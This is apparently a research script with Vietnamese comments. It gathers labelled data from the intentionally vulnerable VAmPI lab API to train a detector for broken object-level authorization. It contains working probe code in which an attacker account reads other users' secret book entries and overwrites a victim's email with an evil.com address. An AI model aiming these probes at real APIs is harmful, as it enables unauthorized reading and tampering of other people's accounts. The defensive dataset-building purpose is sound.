"""Thu DỮ LIỆU THẬT từ VAmPI (chế độ vulnerable, cổng mặc định 5002).

VAmPI có auth khác DVRA (login JSON trả auth_token, Bearer) nên script tự gọi HTTP,
nhưng GHI RA CÙNG SCHEMA record như collector DVRA -> ghép cross-lab được.

Kịch bản BOLA:
  - books : victim tạo book có 'secret' (marker); attacker GET /books/v1/{title}
            -> lộ secret của người khác = BOLA (nhãn 1). Âm: chính chủ đọc; id không tồn tại.
  - email : attacker PUT /users/v1/{victim}/email -> sửa được email người khác = BOLA (nhãn 1).
            Âm: attacker sửa email của CHÍNH MÌNH. (Khôi phục lại email sau khi thử.)

Ví dụ:
  python scripts/01_collect_vampi.py --base-url http://localhost:5002 --seeds 0 1 2 3 4 --n-objects 8
"""
from __future__ import annotations

import argparse
import sys
import time
from pathlib import Path

import requests

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))
from bola_ml.dataset import label_distribution, save_records  # noqa: E402


class V:
    def __init__(self, base_url: str):
        self.base = base_url.rstrip("/")
        self.tok: dict[str, str] = {}

    def _req(self, method, path, *, token=None, json_body=None):
        h = {"Accept": "application/json"}
        if token:
            h["Authorization"] = f"Bearer {token}"
        t0 = time.perf_counter()
        r = requests.request(method, self.base + path, headers=h, json=json_body, timeout=15)
        el = (time.perf_counter() - t0) * 1000
        try:
            j = r.json()
        except ValueError:
            j = None
        return r.status_code, el, j, r.text[:2000]

    def ensure_db(self):
        self._req("GET", "/createdb")

    def register(self, u, p, email):
        self._req("POST", "/users/v1/register",
                  json_body={"username": u, "password": p, "email": email})

    def login(self, u, p) -> str | None:
        _, _, j, _ = self._req("POST", "/users/v1/login",
                               json_body={"username": u, "password": p})
        return (j or {}).get("auth_token")


def rec(**kw):
    return {
        "lab": "vampi", "seed": kw["seed"], "endpoint_id": kw["eid"],
        "object_id": str(kw["oid"]), "seq_role": kw["seq"], "actor_role": kw["actor"],
        "method": kw["method"], "status": kw["status"], "elapsed_ms": round(kw["el"], 2),
        "resp_len": len(kw["text"] or ""), "id_in_path": kw["id_in_path"],
        "id_in_body": kw.get("id_in_body", False), "id_owner": kw["id_owner"],
        "actor_has_token": kw["has_token"], "token_matches_owner": kw["tmo"],
        "resp_contains_victim_marker": bool(kw["marker"]) and kw["marker"] in (kw["text"] or ""),
        "label": int(kw["label"]),
    }


def collect_seed(api: V, seed: int, n_objects: int) -> list[dict]:
    out: list[dict] = []
    vu, au = f"victim_s{seed}", f"attacker_s{seed}"
    vmail, amail = f"{vu}@mail.com", f"{au}@mail.com"
    api.register(vu, "pass_v", vmail)
    api.register(au, "pass_a", amail)
    vt, at = api.login(vu, "pass_v"), api.login(au, "pass_a")
    if not vt or not at:
        raise SystemExit(f"[seed {seed}] đăng nhập VAmPI thất bại (createdb chưa chạy?)")

    # --- books: BOLA đọc secret người khác ---
    for i in range(n_objects):
        title = f"vbk_{seed}_{i}"
        marker = f"SECRET-{seed}-{i}-xyz"
        api._req("POST", "/books/v1", token=vt, json_body={"book_title": title, "secret": marker})
        # CONTROL: chính chủ đọc
        s, el, _, txt = api._req("GET", f"/books/v1/{title}", token=vt)
        out.append(rec(seed=seed, eid="book_get", oid=title, seq="CONTROL", actor="victim",
                       method="GET", status=s, el=el, text=txt, id_in_path=True,
                       id_owner="self", has_token=True, tmo=True, marker=marker, label=0))
        # PROBE: attacker đọc book của victim
        s, el, _, txt = api._req("GET", f"/books/v1/{title}", token=at)
        leaked = marker in (txt or "")
        out.append(rec(seed=seed, eid="book_get", oid=title, seq="PROBE", actor="attacker",
                       method="GET", status=s, el=el, text=txt, id_in_path=True,
                       id_owner="other", has_token=True, tmo=False, marker=marker,
                       label=1 if (s == 200 and leaked) else 0))
        # NEG: id không tồn tại
        s, el, _, txt = api._req("GET", f"/books/v1/nope_{seed}_{i}", token=at)
        out.append(rec(seed=seed, eid="book_get", oid=f"{title}_missing", seq="PROBE",
                       actor="attacker", method="GET", status=s, el=el, text=txt,
                       id_in_path=True, id_owner="none", has_token=True, tmo=False,
                       marker=marker, label=0))

    # --- email: BOLA sửa email người khác ---
    mk = f"pwned_{seed}@evil.com"
    s, el, _, txt = api._req("PUT", f"/users/v1/{vu}/email", token=at, json_body={"email": mk})
    # xác minh email victim có đổi không
    _, _, j2, _ = api._req("GET", f"/users/v1/{vu}")
    changed = isinstance(j2, dict) and j2.get("email") == mk
    out.append(rec(seed=seed, eid="email_update", oid=vu, seq="PROBE", actor="attacker",
                   method="PUT", status=s, el=el, text=txt, id_in_path=True,
                   id_owner="other", has_token=True, tmo=False, marker=mk,
                   label=1 if changed else 0))
    if changed:  # khôi phục
        api._req("PUT", f"/users/v1/{vu}/email", token=at, json_body={"email": vmail})
    # NEG: attacker sửa email của chính mình (hợp lệ)
    s, el, _, txt = api._req("PUT", f"/users/v1/{au}/email", token=at,
                             json_body={"email": f"new_{amail}"})
    out.append(rec(seed=seed, eid="email_update", oid=au, seq="PROBE", actor="attacker",
                   method="PUT", status=s, el=el, text=txt, id_in_path=True,
                   id_owner="self", has_token=True, tmo=True, marker="", label=0))
    return out


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", default="http://localhost:5002")
    ap.add_argument("--seeds", type=int, nargs="+", default=[0, 1, 2, 3, 4])
    ap.add_argument("--n-objects", type=int, default=8)
    args = ap.parse_args()

    api = V(args.base_url)
    api.ensure_db()
    allr = []
    for seed in args.seeds:
        recs = collect_seed(api, seed, args.n_objects)
        out = ROOT / "data" / "raw" / f"vampi_seed{seed}.jsonl"
        save_records(recs, out)
        print(f"[seed {seed}] {len(recs)} record -> {out}")
        allr += recs
    print("Tổng VAmPI:", label_distribution(allr))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
